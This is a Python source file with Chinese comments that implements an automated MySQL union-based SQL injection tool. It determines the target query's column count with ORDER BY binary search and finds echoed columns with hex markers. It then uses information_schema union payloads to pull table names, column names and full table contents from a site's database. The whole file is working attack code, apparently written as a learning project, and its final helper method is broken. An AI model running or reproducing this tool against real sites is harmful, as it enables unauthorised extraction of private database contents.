"""
union 注入：列数 → 表名 → 列名 → 数据。

流程：
    1. get_count()      用 order by 二分数出列数；
    2. _find_visible()  用标记值找出哪些列会回显；
    3. get_tables()     union 取 information_schema.tables 里的表名；
    4. get_columns(t)   union 取指定表的列名；
    5. get_data(t, c)   union 取指定表的行数据。

站点差异（数 列数 时用）：
    a 类：合法回显数据，非法报错      → 报错 / keyword 都能判断
    b 类：合法不回显、非法报错      → 只能用报错判断
    c 类：报错被关掉，只靠数据差异    → 只能用 keyword 判断
    所以先发 order by 1 和 order by 500 探测站点类型，再选判据二分。

使用说明：
    union 取数时 prefix 要用"查不到数据"的值（如 -1'），
    否则原查询的第一行会占住回显位，union 出来的行看不到。

名词说明（与 sqli_blind.py 一致）：
    prefix   闭合原 sql 语句引号部分的注入前缀，如 -1'
    suffix   注释原查询剩余部分的注释符，如 " -- "
    keyword  判断标志：页面"有数据"时才出现的一段文字

命名说明：
    本文件全部使用小写：类名 unioninjection，常量 max_column_count 等。
    标记值形如 zz0zz、zz1zz，其中 0、1 是列的下标。
"""

import html
import re

from requests import RequestException as request_exception

from sqli_blind import COLUMN_SEPARATOR_HEX as column_separator_hex
from sqli_blind import SQLInjection as sql_injection

# order by 二分的列数范围：
#   min_column_count = 1 是下限（任何查询至少 1 列）
#   max_column_count = 50 是上限（一般站点不会超过 50 列）
min_column_count = 1
max_column_count = 50

# 探测站点类型用的两个值：
#   order by 1   一定合法（任何查询至少 1 列）
#   order by 500 一定非法（几乎不可能有 500 列）
valid_probe_column = 1
invalid_probe_column = 500

# 回显列探测用的标记模板；{index} 会被替换成列下标，生成 zz0zz、zz1zz ...
marker_template = "zz{index}zz"

# 结果用两个 ~ 包住，便于用正则从整页 html 里抠出来
result_delimiter = "~"
# 0x7e 是 ~ 的十六进制写法；sql 里直接写 ~ 容易被过滤，用 0x7e 更稳
result_delimiter_hex = "0x7e"

# 判断页面是否返回 sql 报错的特征词。
# 匹配前会把页面文本转小写，所以这里也全部用小写。
error_keywords = (
    "unknown column",
    "you have an error in your sql syntax",
    "error in your sql",
    "sql syntax",
    "mysql_",
    "warning: mysqli",
)

# information_schema 是 mysql 自带的元数据库，表和列的信息都在里面
information_schema_tables = "information_schema.tables"
information_schema_columns = "information_schema.columns"

# 三条 union 子查询模板，魔法值集中在这里：
#   {delimiter} 结果分隔符（0x7e）
#   {schema}    information_schema 里的表名
#   {table_hex} 表名的十六进制，避免引号被转义
#   {columns}   concat_ws 拼好的列
table_expression_template = (
    "concat({delimiter},(select group_concat(table_name) from {schema} "
    "where table_schema=database()),{delimiter})"
)
column_expression_template = (
    "concat({delimiter},(select group_concat(column_name) from {schema} "
    "where table_name={table_hex}),{delimiter})"
)
data_expression_template = (
    "concat({delimiter},(select group_concat({columns}) from {table}),{delimiter})"
)


class unioninjection(sql_injection):
    """先用 order by 数出列数，再用 union 取表名、列名和数据。

    继承 sqli_blind.SQLInjection，复用它的：
        - session / _get()      发请求
        - get_params_name()     找参数名
        - log_info() 等         打日志
    本类只负责 union 注入自己的流程。
    """

    # 站点类型：a / b / c / a/b；探测前是 None
    site_type = None

    # 注入类型：这个类做的是联合注入
    injection_type = "联合注入"

    def action(self, dump=False):
        """一步跑完：列数 → 回显列 → 表名 → 列名。

        dump=True 时，继续调用 get_data() 把每张表的数据也取出来；
        默认 False，只枚举结构，避免数据量大时刷屏。
        """
        self.log_info(f"[+] 注入类型：{self.injection_type}")

        column_count = self.get_count()
        if not column_count:
            return None

        visible_columns = self._find_visible(column_count)
        if not visible_columns:
            self.log_error("[-] 没有找到可回显的列，无法进行 union 注入")
            return None

        # 这里只用第一个可回显列：先跑通流程，不追求覆盖所有回显位
        for column_index in range(len(visible_columns)):
            tables = self.get_tables(column_count, visible_columns[column_index])
            result = {}
            for table in tables:
                result[table] = self.get_columns(
                    table, column_count, visible_columns[column_index]
                )
            # 每张表拼成一行文本存进列表，最后一次性返回
            lines = [
                f"表名:{table}\n列名:{columns}" for table, columns in result.items()
            ]

            if dump:
                # 接着取数据：表名和列名都已经知道了，直接交给 get_data()
                for table, table_columns in result.items():
                    if not table_columns:
                        continue
                    data = self.get_data(
                        table,
                        table_columns,
                        column_count,
                        visible_columns[column_index],
                    )
                    lines.append(f"数据:{table}\n{data}")

            return "\n".join(lines)  # join：用换行把列表里的字符串接成一整段
        return None

    def _ensure_parameter(self):
        """返回注入参数名；没有锁定时默认取第一个。"""
        if self.target_param:
            return self.target_param
        parameter_names = self.get_params_name()
        self.target_param = parameter_names[0]
        if len(parameter_names) > 1:  # 内置函数 len()：判断是否不止一个参数
            self.log_warning(
                f"url/post 里有多个参数 {parameter_names}，默认只用第一个 {self.target_param}"
            )
        return self.target_param

    @staticmethod
    def is_error(text):
        """判断页面文本里有没有 sql 报错特征。

        先把页面文本转小写再匹配，这样 "Unknown column" 和
        "unknown column" 都能认出来。
        """
        lowered = text.lower()
        return any(
            keyword in lowered for keyword in error_keywords
        )  # 内置函数 any()：任意一个特征命中就算报错

    def _detect_signal(self, parameter):
        """判断页面响应属于 a / b / c 哪一类（页面类型，不是注入类型）。

        两个探针：
            order by 1   一定合法；
            order by 500 一定非法。

        三种页面响应：
            a 类：合法页有数据、非法页报错        → 报错和 keyword 都能用
            b 类：合法页没数据、非法页报错        → 只能用报错
            c 类：两边都不报错、只有数据差异      → 只能用 keyword
        """
        valid_payload = f"{self.prefix} order by {valid_probe_column}{self.suffix}"
        invalid_payload = f"{self.prefix} order by {invalid_probe_column}{self.suffix}"
        try:
            valid_response = self._get(parameter, valid_payload)
            invalid_response = self._get(parameter, invalid_payload)
        except request_exception as exception:
            self.log_error(f"[-] 探测站点类型失败：{exception}")
            return None

        valid_error = self.is_error(valid_response.text)
        invalid_error = self.is_error(invalid_response.text)
        valid_keyword = bool(self.keyword) and self.keyword in valid_response.text
        invalid_keyword = bool(self.keyword) and self.keyword in invalid_response.text

        # 情况一：合法不报错、非法报错 → 报错可用，再按 keyword 细分 a / b
        if not valid_error and invalid_error:
            if valid_keyword and not invalid_keyword:
                self.site_type = "a"
                self.log_info(
                    "[+] 页面响应类型：a 类（合法回显数据、非法报错），报错和 keyword 都能用，使用报错判断"
                )
            elif self.keyword:
                self.site_type = "b"
                self.log_info(
                    "[+] 页面响应类型：b 类（合法不回显、非法报错），只能用报错判断"
                )
            else:
                self.site_type = "a/b"
                self.log_info(
                    "[+] 页面响应类型：a/b 类（合法不报错、非法报错，未给 keyword 无法细分），使用报错判断"
                )
            return "error"

        # 情况二：两边都不报错，只能靠页面数据差异 → c 类
        if not valid_error and not invalid_error:
            if valid_keyword and not invalid_keyword:
                self.site_type = "c"
                self.log_info(
                    "[+] 页面响应类型：c 类（报错被关、只靠数据差异），只能用 keyword 判断"
                )
                return "keyword"
            self.log_error("[-] 两边都不报错，keyword 也没有差异，判断不出站点类型")
            return None

        # 情况三：合法页反而报错，或两边都报错 → 不符合 a/b/c
        self.log_error("[-] order by 1 与 order by 500 的响应不符合 a / b / c 任一类型")
        return None

    def get_count(self):
        """用 order by 二分出原查询的列数。

        order by N 合法 → 列数 >= N；报错 → 列数 < N。
        所以可以用二分快速逼近真实列数。
        """
        parameter = self._ensure_parameter()
        signal = self._detect_signal(parameter)
        if signal is None:
            return None

        lower_bound = min_column_count
        upper_bound = max_column_count
        answer = 0
        while lower_bound <= upper_bound:
            middle = (lower_bound + upper_bound) // 2
            payload = f"{self.prefix} order by {middle}{self.suffix}"
            self.log_info(f"[+] {payload}")
            try:
                response = self._get(parameter, payload)
            except request_exception as exception:
                self.log_error(f"[-] {exception} {payload}")
                return None

            if signal == "error":
                # 页面不报错，说明 middle 还在列数范围内
                is_valid = not self.is_error(response.text)
            else:
                # 判断标志还在，说明页面正常返回了数据
                is_valid = self.keyword in response.text

            if is_valid:
                answer = middle
                lower_bound = middle + 1  # 合法 → 往大找
            else:
                upper_bound = middle - 1  # 非法 → 往小找

        self.log_info(f"[+] 列数：{answer}")
        return answer

    def _union_text(self, column_count, position, expression):
        """把 expression 放到第 position 列，其余列填 null，执行 union 并返回整页文本。

        union 两边的列数必须一致，不查的列用 null 占位最简单。
        """
        parameter = self._ensure_parameter()
        select_columns = ["null"] * column_count
        select_columns[position] = expression
        payload = f"{self.prefix} union select {','.join(select_columns)}{self.suffix}"
        self.log_info(f"[+] {payload}")
        return self._get(parameter, payload).text

    @staticmethod
    def _extract(text):
        """从整页 html 里抠出两个 ~ 之间的内容。

        正则含义：
            ~([^~]*)~   第一个 ~ 和第二个 ~ 之间、且中间不能再有 ~ 的内容
        """
        delimiter = re.escape(result_delimiter)
        match = re.search(
            f"{delimiter}([^{delimiter}]*){delimiter}", html.unescape(text)
        )
        return match.group(1) if match else None

    def _find_visible(self, column_count):
        """找出哪些列会把内容回显到页面上。

        做法：每一列塞一个不一样的标记（zz0zz、zz1zz ...），
        页面里出现哪个标记，就说明那一列是显位列。
        """
        markers = [marker_template.format(index=index) for index in range(column_count)]
        # 把标记转成十六进制（0x7a7a307a7a），避免 sql 里出现引号
        expressions = ",".join("0x" + marker.encode().hex() for marker in markers)
        parameter = self._ensure_parameter()
        payload = f"{self.prefix} union select {expressions}{self.suffix}"
        self.log_info(f"[+] {payload}")

        try:
            text = html.unescape(self._get(parameter, payload).text)
        except request_exception as exception:
            self.log_error(f"[-] 探测回显列失败：{exception}")
            return []

        visible_columns = [
            index for index, marker in enumerate(markers) if marker in text
        ]
        self.log_info(f"[+] 回显列：{visible_columns}")
        return visible_columns

    def get_tables(self, column_count, position):
        """用 union 一次取出当前库的所有表名。

        group_concat(table_name) 会把多行表名拼成 "users,emails"。
        注意：默认最多 1024 字节，表特别多时会被截断。
        """
        expression = table_expression_template.format(
            delimiter=result_delimiter_hex,
            schema=information_schema_tables,
        )
        try:
            text = self._union_text(column_count, position, expression)
        except request_exception as exception:
            self.log_error(f"[-] 取表名失败：{exception}")
            return []

        data = self._extract(text)
        tables = [table.strip() for table in (data or "").split(",") if table.strip()]
        self.log_info(f"[+] 表名：{tables}")
        return tables

    def get_columns(self, table, column_count, position):
        """取指定表的列名。

        表名用十六进制（如 users → 0x7573657273），
        这样不用在 sql 里写引号，减少被转义/过滤的概率。
        """
        table_hexadecimal = "0x" + table.encode().hex()
        expression = column_expression_template.format(
            delimiter=result_delimiter_hex,
            schema=information_schema_columns,
            table_hex=table_hexadecimal,
        )
        try:
            text = self._union_text(column_count, position, expression)
        except request_exception as exception:
            self.log_error(f"[-] 取列名失败：{exception}")
            return []

        data = self._extract(text)
        columns = [
            column.strip() for column in (data or "").split(",") if column.strip()
        ]
        self.log_info(f"[+] 表 {table} 的列名：{columns}")
        return columns

    def get_data(self, table, columns, column_count, position):
        """取指定表的数据。

        多列用 concat_ws(0x3a, 列1, 列2) 拼成 "值1:值2"，
        这样一行数据能放在同一个回显位里返回。
        """
        concatenated_columns = f"concat_ws({column_separator_hex},{','.join(columns)})"
        expression = data_expression_template.format(
            delimiter=result_delimiter_hex,
            columns=concatenated_columns,
            table=table,
        )
        try:
            text = self._union_text(column_count, position, expression)
        except request_exception as exception:
            self.log_error(f"[-] 取数据失败：{exception}")
            return []

        data = self._extract(text)
        rows = [row for row in (data or "").split(",") if row]
        self.log_info(f"[+] 表 {table} 的数据：{rows}")
        return rows

    def get_value(self):
        self.get_data()
